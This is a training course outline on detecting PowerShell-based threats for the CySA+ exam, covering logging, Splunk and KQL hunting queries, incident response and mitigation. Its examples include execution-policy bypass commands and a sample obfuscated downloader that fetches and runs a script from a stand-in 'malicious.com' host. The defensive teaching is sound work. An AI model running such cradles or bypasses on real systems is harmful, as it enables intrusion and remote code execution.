# PowerShell Analysis
## CySA+ Script-Based Threat Detection

### Course Overview
This course covers the essential concepts and practical skills needed for analyzing PowerShell-based threats in cybersecurity investigations, aligned with CySA+ certification objectives.

---

## Learning Objectives
By the end of this course, students will be able to
- Understand PowerShell fundamentals and its role in security
- Identify malicious PowerShell usage patterns and techniques
- Analyze PowerShell logs and artifacts for threat detection
- Implement detection rules and monitoring strategies
- Respond to PowerShell-based incidents effectively

---

## Module 1 PowerShell Fundamentals

### What is PowerShell
PowerShell is a powerful command-line shell and scripting language built on the .NET Framework, designed for system administration, configuration management, and automation.

### PowerShell Architecture
- Command-Line Interface (CLI) Interactive shell environment
- .NET Integration Access to full .NET Framework capabilities
- Object-Oriented Works with .NET objects, not just text
- Extensible Custom cmdlets, modules, and functions
- Cross-Platform PowerShell Core runs on Windows, Linux, and macOS

### Key Components
- Cmdlets Built-in commands (Verb-Noun format)
- Functions User-defined reusable code blocks
- Modules Collections of related cmdlets and functions
- Scripts Files containing PowerShell commands (.ps1)
- Execution Policy Security feature controlling script execution

### PowerShell Versions
- Windows PowerShell 5.1 Built into Windows, .NET Framework-based
- PowerShell Core 6.x Cross-platform, .NET Core-based
- PowerShell 7.x Unified version combining Windows PowerShell and Core

---

## Module 2 PowerShell in the Threat Landscape

### Why Attackers Use PowerShell
- Living off the Land Legitimate tool already present on systems
- Fileless Attacks Can execute entirely in memory
- Evasion Capabilities Built-in obfuscation and encoding methods
- Extensive Functionality Full access to Windows APIs and .NET
- Administrative Privileges Often runs with elevated permissions

### Common Attack Vectors
- Initial Access Malicious macros, email attachments
- Persistence Scheduled tasks, WMI event subscriptions
- Privilege Escalation PowerUp, PowerSploit modules
- Lateral Movement PSExec, WMI, PowerShell remoting
- Data Exfiltration HTTPHTTPS, DNS tunneling
- Command and Control Empire, Cobalt Strike beacons

### Attack Frameworks Using PowerShell
- PowerSploit Post-exploitation framework
- Empire Post-exploitation agent
- Cobalt Strike Commercial adversary simulation tool
- Metasploit Penetration testing framework
- PowerShell Empire Python-based post-exploitation framework

---

## Module 3 Malicious PowerShell Techniques

### Obfuscation Methods

#### String Obfuscation
- Base64 encoding
- Character substitution
- String concatenation
- Variable substitution

#### Command Obfuscation
- Alias usage (`iex` instead of `Invoke-Expression`)
- Parameter abbreviation
- Case manipulation
- Backtick insertion

#### Advanced Obfuscation
- Invoke-Obfuscation Automated PowerShell obfuscation
- ISE-Steroids Interactive obfuscation techniques
- Custom encoding schemes
- Dynamic code generation

### Execution Techniques

#### Direct Execution
```powershell
powershell.exe -Command malicious code here
powershell.exe -EncodedCommand base64
```

#### Bypass Techniques
```powershell
# Execution policy bypass
powershell.exe -ExecutionPolicy Bypass -File script.ps1

# Hidden window execution
powershell.exe -WindowStyle Hidden -Command code

# No profile loading
powershell.exe -NoProfile -Command code
```

#### Living off the Land Binaries (LOLBins)
- PowerShell.exe Traditional PowerShell executable
- Pwsh.exe PowerShell Core executable
- PowerShell_ISE.exe Integrated Scripting Environment
- SyncAppvPublishingServer.exe Can execute PowerShell
- Runspace Direct .NET PowerShell execution

### Fileless Attack Patterns
- Memory-only execution No files written to disk
- Registry storage Hiding payloads in registry keys
- WMI repository Using WMI for persistence and storage
- Process injection Injecting into legitimate processes

---

## Module 4 PowerShell Logging and Monitoring

### PowerShell Logging Capabilities

#### Module Logging
- Logs cmdlet execution from specified modules
- Captures parameter values and output
- Windows Event ID 4103

#### Script Block Logging
- Logs PowerShell script blocks as they execute
- Automatic obfuscation detection and logging
- Windows Event ID 4104

#### Transcription Logging
- Creates text-based transcript of PowerShell sessions
- Captures all input and output
- File-based logging with configurable location

#### PowerShell Operational Log
- High-level PowerShell engine events
- Session startstop, command execution
- Windows Event ID 4100-4106

### Event Log Locations
```
Windows Event Logs
- Applications and Services LogsMicrosoftWindowsPowerShellOperational
- Applications and Services LogsWindows PowerShell
```

### Enabling Enhanced Logging
```powershell
# Enable Script Block Logging via Registry
Set-ItemProperty -Path HKLMSOFTWAREPoliciesMicrosoftWindowsPowerShellScriptBlockLogging -Name EnableScriptBlockLogging -Value 1

# Enable Transcription Logging
Set-ItemProperty -Path HKLMSOFTWAREPoliciesMicrosoftWindowsPowerShellTranscription -Name EnableTranscripting -Value 1
```

---

## Module 5 Analysis Tools and Techniques

### Native Windows Tools

#### Event Viewer
- Navigate to PowerShell logs
- Filter by Event IDs
- Export logs for analysis

#### PowerShell Command History
```powershell
# View command history
Get-History

# History file location (PSReadLine)
Get-Content (Get-PSReadLineOption).HistorySavePath
```

#### Windows PowerShell ISE
- Built-in debugging capabilities
- Script analysis and testing
- Interactive development environment

### Specialized Analysis Tools

#### PowerShell_Decoder
- Automated deobfuscation tool
- Handles common obfuscation techniques
- Command-line and GUI versions

#### PSDecode
- PowerShell script decoder and analyzer
- Supports multiple obfuscation methods
- Integration with other security tools

#### Revoke-Obfuscation
- Advanced PowerShell deobfuscation
- Machine learning-based detection
- Academic research tool

#### CyberChef
- Web-based data transformation tool
- PowerShell decoding recipes
- Base64, URL encoding, and more

### SIEM Integration
- Splunk PowerShell app and searches
- Elastic Stack Winlogbeat PowerShell module
- Azure Sentinel PowerShell hunting queries
- QRadar PowerShell log source extensions

---

## Module 6 Threat Hunting and Detection

### Detection Strategies

#### Signature-Based Detection
- Known malicious PowerShell scripts
- IOC matching (hashes, strings)
- YARA rules for PowerShell content

#### Behavioral Detection
- Unusual PowerShell execution patterns
- Suspicious parameter combinations
- Anomalous network connections

#### Statistical Analysis
- Command frequency analysis
- Length and entropy analysis
- Time-based pattern detection

### Common Malicious Indicators

#### Suspicious Parameters
```powershell
-EncodedCommand
-WindowStyle Hidden
-ExecutionPolicy Bypass
-NoProfile
-NonInteractive
```

#### Dangerous Cmdlets
```powershell
Invoke-Expression (iex)
Invoke-Command
New-Object System.Net.WebClient
Start-Process
Add-Type
[System.Reflection.Assembly]Load
```

#### Obfuscation Indicators
- High character entropy
- Unusual character frequency
- Base64 encoded strings
- Excessive use of special characters

### Hunting Queries

#### Splunk Examples
```spl
# Encoded PowerShell commands
index=windows source=WinEventLogMicrosoft-Windows-PowerShellOperational EventCode=4104  search encodedcommand OR -enc

# Suspicious PowerShell network activity
index=windows source=WinEventLogMicrosoft-Windows-PowerShellOperational EventCode=4104  search WebClient OR DownloadString OR DownloadFile
```

#### KQL Examples (Azure Sentinel)
```kql
 PowerShell script block logging
Event
 where EventLog == Microsoft-Windows-PowerShellOperational
 where EventID == 4104
 where EventData contains Invoke-Expression or EventData contains DownloadString
```

---

## Module 7 Incident Response Procedures

### Initial Response Steps

#### Containment
1. Isolate affected systems from network
2. Preserve running processes and memory
3. Stop malicious PowerShell processes if safe
4. Document current system state

#### Collection
1. Export PowerShell event logs
2. Collect PowerShell transcripts
3. Acquire memory dumps
4. Preserve file system artifacts

#### Analysis Workflow
1. Timeline creation from log events
2. Script reconstruction from fragments
3. Deobfuscation of malicious code
4. IOC extraction for threat intelligence

### PowerShell Artifact Locations

#### Windows Registry
```
HKCUSoftwareMicrosoftWindowsCurrentVersionExplorerRunMRU
HKLMSOFTWAREMicrosoftWindowsCurrentVersionRun
```

#### File System Locations
```
%APPDATA%MicrosoftWindowsPowerShellPSReadLine
%LOCALAPPDATA%MicrosoftWindowsPowerShell
```

#### WMI Repository
```powershell
# Check for WMI event subscriptions
Get-WmiObject -Class __EventFilter -Namespace rootsubscription
Get-WmiObject -Class __EventConsumer -Namespace rootsubscription
Get-WmiObject -Class __FilterToConsumerBinding -Namespace rootsubscription
```

### Evidence Preservation
- Legal hold considerations
- Chain of custody documentation
- Hash validation of collected artifacts
- Secure storage and access controls

---

## Module 8 Advanced Analysis Techniques

### Script Reconstruction

#### Fragment Assembly
- Combining partial script blocks from logs
- Reconstructing obfuscated commands
- Identifying missing code segments

#### Dynamic Analysis
- Controlled execution in sandboxed environments
- Monitoring API calls and network activity
- Behavioral pattern identification

#### Static Analysis
- Code flow analysis without execution
- String extraction and analysis
- Cryptographic constant identification

### Malware Family Analysis

#### Empire Framework
- Characteristic command structures
- Staging and communication patterns
- Module identification techniques

#### Cobalt Strike
- Beacon configuration extraction
- C2 communication analysis
- Post-exploitation module detection

#### PowerShell-based RATs
- Remote access trojan characteristics
- Persistence mechanism analysis
- Data exfiltration pattern recognition

### Attribution and Threat Intelligence

#### TTPs Mapping
- MITRE ATT&CK framework alignment
- Technique identification and classification
- Campaign and group attribution indicators

#### IOC Development
- Hash-based indicators
- Network-based indicators
- Behavioral indicators

---

## Module 9 Prevention and Mitigation

### PowerShell Security Controls

#### Execution Policy
```powershell
# View current execution policy
Get-ExecutionPolicy

# Set restricted execution policy
Set-ExecutionPolicy Restricted

# Bypass execution policy (attacker technique)
powershell.exe -ExecutionPolicy Bypass
```

#### Constrained Language Mode
- Restricts PowerShell functionality
- Limits access to .NET methods
- Prevents many attack techniques

#### Just Enough Administration (JEA)
- Role-based access control
- Limited PowerShell endpoints
- Audited administrative sessions

#### Application Control
- Windows Defender Application Control (WDAC)
- AppLocker PowerShell rules
- Code signing requirements

### Monitoring and Detection

#### Enhanced Logging Configuration
```powershell
# Group Policy settings for enhanced logging
Computer ConfigurationAdministrative TemplatesWindows ComponentsWindows PowerShell
```

#### Anti-Malware Integration
- Windows Defender PowerShell protection
- Third-party endpoint protection
- Behavioral analysis engines

#### Network Monitoring
- DNS query monitoring
- HTTPHTTPS traffic analysis
- Command and control detection

### User Education and Awareness
- Phishing recognition training
- Social engineering awareness
- Incident reporting procedures
- Security policy compliance

---

## Module 10 Hands-On Analysis Examples

### Example 1 Obfuscated Downloader Analysis

#### Scenario
Suspicious PowerShell command detected in logs with heavy obfuscation.

#### Analysis Steps
1. Extract base64 content from event logs
2. Decode and deobfuscate using PowerShell_Decoder
3. Identify download URLs and file locations
4. Analyze payload functionality
5. Create IOCs for detection rules

#### Sample Obfuscated Command
```powershell
powershell.exe -nop -w hidden -c IEX ((new-object net.webclient).downloadstring('httpmalicious.compayload.ps1'))
```

### Example 2 Memory-Resident Attack Investigation

#### Scenario
System exhibiting signs of compromise with no obvious file system artifacts.

#### Investigation Process
1. Memory dump acquisition using forensic tools
2. PowerShell process analysis in memory
3. String extraction from process memory
4. Script reconstruction from memory fragments
5. Network connection analysis

### Example 3 PowerShell Empire Detection

#### Scenario
Network monitoring alerts on suspicious PowerShell HTTP traffic.

#### Analysis Workflow
1. Traffic capture and analysis
2. PowerShell log correlation
3. Empire agent identification
4. C2 communication decoding
5. Lateral movement tracking

---

## Module 11 Integration with Security Operations

### SOAR Integration

#### Automated Response Actions
- PowerShell process termination
- Script quarantine and analysis
- IOC propagation to security tools
- Incident ticket creation

#### Playbook Development
- Standardized response procedures
- Escalation criteria and workflows
- Evidence collection automation

### Threat Intelligence Integration

#### IOC Sharing
- STIXTAXII format compatibility
- Threat intelligence platform integration
- Community sharing initiatives

#### Threat Hunting Automation
- Automated query execution
- Scheduled threat hunting jobs
- Alert generation and prioritization

### Metrics and Reporting

#### Key Performance Indicators
- Mean time to detection (MTTD)
- Mean time to response (MTTR)
- False positive rates
- Coverage effectiveness

#### Executive Reporting
- Threat landscape summaries
- Risk assessment updates
- Security posture improvements
- ROI on security investments

---

## Module 12 Legal and Compliance Considerations

### Evidence Handling

#### Digital Forensics Standards
- ISOIEC 270372012 guidelines
- NIST SP 800-86 requirements
- Chain of custody procedures
- Evidence integrity verification

#### Legal Admissibility
- Federal Rules of Evidence
- Daubert standard compliance
- Expert witness preparation
- Technical documentation requirements

### Privacy and Data Protection

#### Regulatory Compliance
- GDPR data protection requirements
- HIPAA healthcare privacy rules
- PCI DSS payment card standards
- Industry-specific regulations

#### Data Minimization
- Scope limitation procedures
- Automated data redaction
- Retention policy compliance
- Secure data destruction

---

## Practical Exercises

### Lab Environment Setup
Students will configure a controlled environment including
- Windows systems with PowerShell logging enabled
- SIEM platform for log analysis
- Malware analysis sandbox
- Network monitoring tools

### Exercise Scenarios

#### Lab 1 Basic PowerShell Log Analysis
Objective Analyze Windows Event Logs to identify malicious PowerShell activity
Skills Event log navigation, basic pattern recognition, timeline creation

#### Lab 2 Obfuscated Script Deobfuscation
Objective Decode and analyze heavily obfuscated PowerShell malware
Skills Manual and automated deobfuscation, static analysis techniques

#### Lab 3 Memory-Based Attack Investigation
Objective Investigate a fileless PowerShell attack using memory forensics
Skills Memory analysis, artifact recovery, script reconstruction

#### Lab 4 Empire Framework Detection
Objective Detect and analyze PowerShell Empire agent activity
Skills Behavioral analysis, C2 communication decoding, lateral movement tracking

#### Lab 5 Threat Hunting Campaign
Objective Develop and execute a PowerShell-focused threat hunting campaign
Skills Query development, automation, reporting, IOC creation

---

## Assessment and Certification Preparation

### CySA+ Exam Objectives Covered

#### Domain 1 Threat and Vulnerability Management
- 1.3 Explain threat intelligence concepts
- 1.6 Explain the importance of proactive threat hunting

#### Domain 2 Software and Systems Security
- 2.1 Explain software assurance best practices
- 2.3 Explain hardware assurance best practices

#### Domain 3 Security Operations and Monitoring
- 3.1 Explain the importance of data sources for incident response
- 3.2 Use appropriate tools for incident response
- 3.3 Apply containment measures during incident response

#### Domain 4 Incident Response
- 4.1 Explain the importance of forensic concepts
- 4.2 Use appropriate forensic tools during incident response
- 4.5 Explain the key aspects of digital forensics documentation

### Exam Preparation Tips
- Understand PowerShell fundamentals and security implications
- Practice log analysis with real-world examples
- Memorize common attack indicators and detection methods
- Know incident response procedures specific to script-based threats
- Study integration approaches with existing security tools

---

## Advanced Topics and Future Considerations

### Emerging Threats
- PowerShell Core attacks on Linux and macOS
- Container-based PowerShell threats
- Cloud environment exploitation
- AI-powered obfuscation techniques

### Technology Evolution
- Enhanced detection capabilities
- Machine learning integration
- Automated response improvements
- Cross-platform security considerations

### Career Development
- Advanced PowerShell security courses
- Specialized certifications (GCFA, GCIH, GCTI)
- Industry conference participation
- Research and development opportunities

---

## Conclusion

PowerShell analysis is a critical skill for modern cybersecurity professionals, as attackers increasingly leverage this powerful platform for malicious activities. Understanding both the legitimate capabilities and malicious applications of PowerShell enables effective threat detection, investigation, and response.

### Key Takeaways
- PowerShell is both a powerful administrative tool and a significant security risk
- Proper logging and monitoring are essential for effective detection
- Obfuscation techniques require specialized analysis skills and tools
- Integration with broader security operations enhances overall effectiveness
- Continuous learning is necessary due to evolving attack techniques

### Next Steps
- Practice with hands-on lab exercises
- Implement enhanced logging in production environments
- Develop and test detection rules
- Build incident response procedures
- Prepare for CySA+ certification exam

---

## Additional Resources

### Essential Tools
- PowerShell_Decoder Automated deobfuscation
- PSDecode Advanced script analysis
- CyberChef Data transformation and analysis
- Event Log Explorer Advanced log analysis
- Volatility Memory forensics framework

### Recommended Reading
- PowerShell for Security Professionals by Nikhil Mittal
- Gray Hat PowerShell by Ben Clark
- Windows PowerShell in Action by Bruce Payette
- SANS PowerShell cheat sheets and references

### Online Resources
- PowerShell Gallery Official module repository
- GitHub PowerSploit Popular attack framework
- SANS Digital Forensics blog Current research and techniques
- Microsoft PowerShell documentation Official reference

### Training and Certification
- SANS SEC505 Securing Windows and PowerShell Automation
- SANS FOR572 Advanced Network Forensics and Analysis
- Microsoft PowerShell certifications
- Vendor-specific security training programs

### Community Resources
- PowerShell.org community forums
- Reddit PowerShell security discussions
- Twitter security researcher feeds
- Professional security organizations and meetups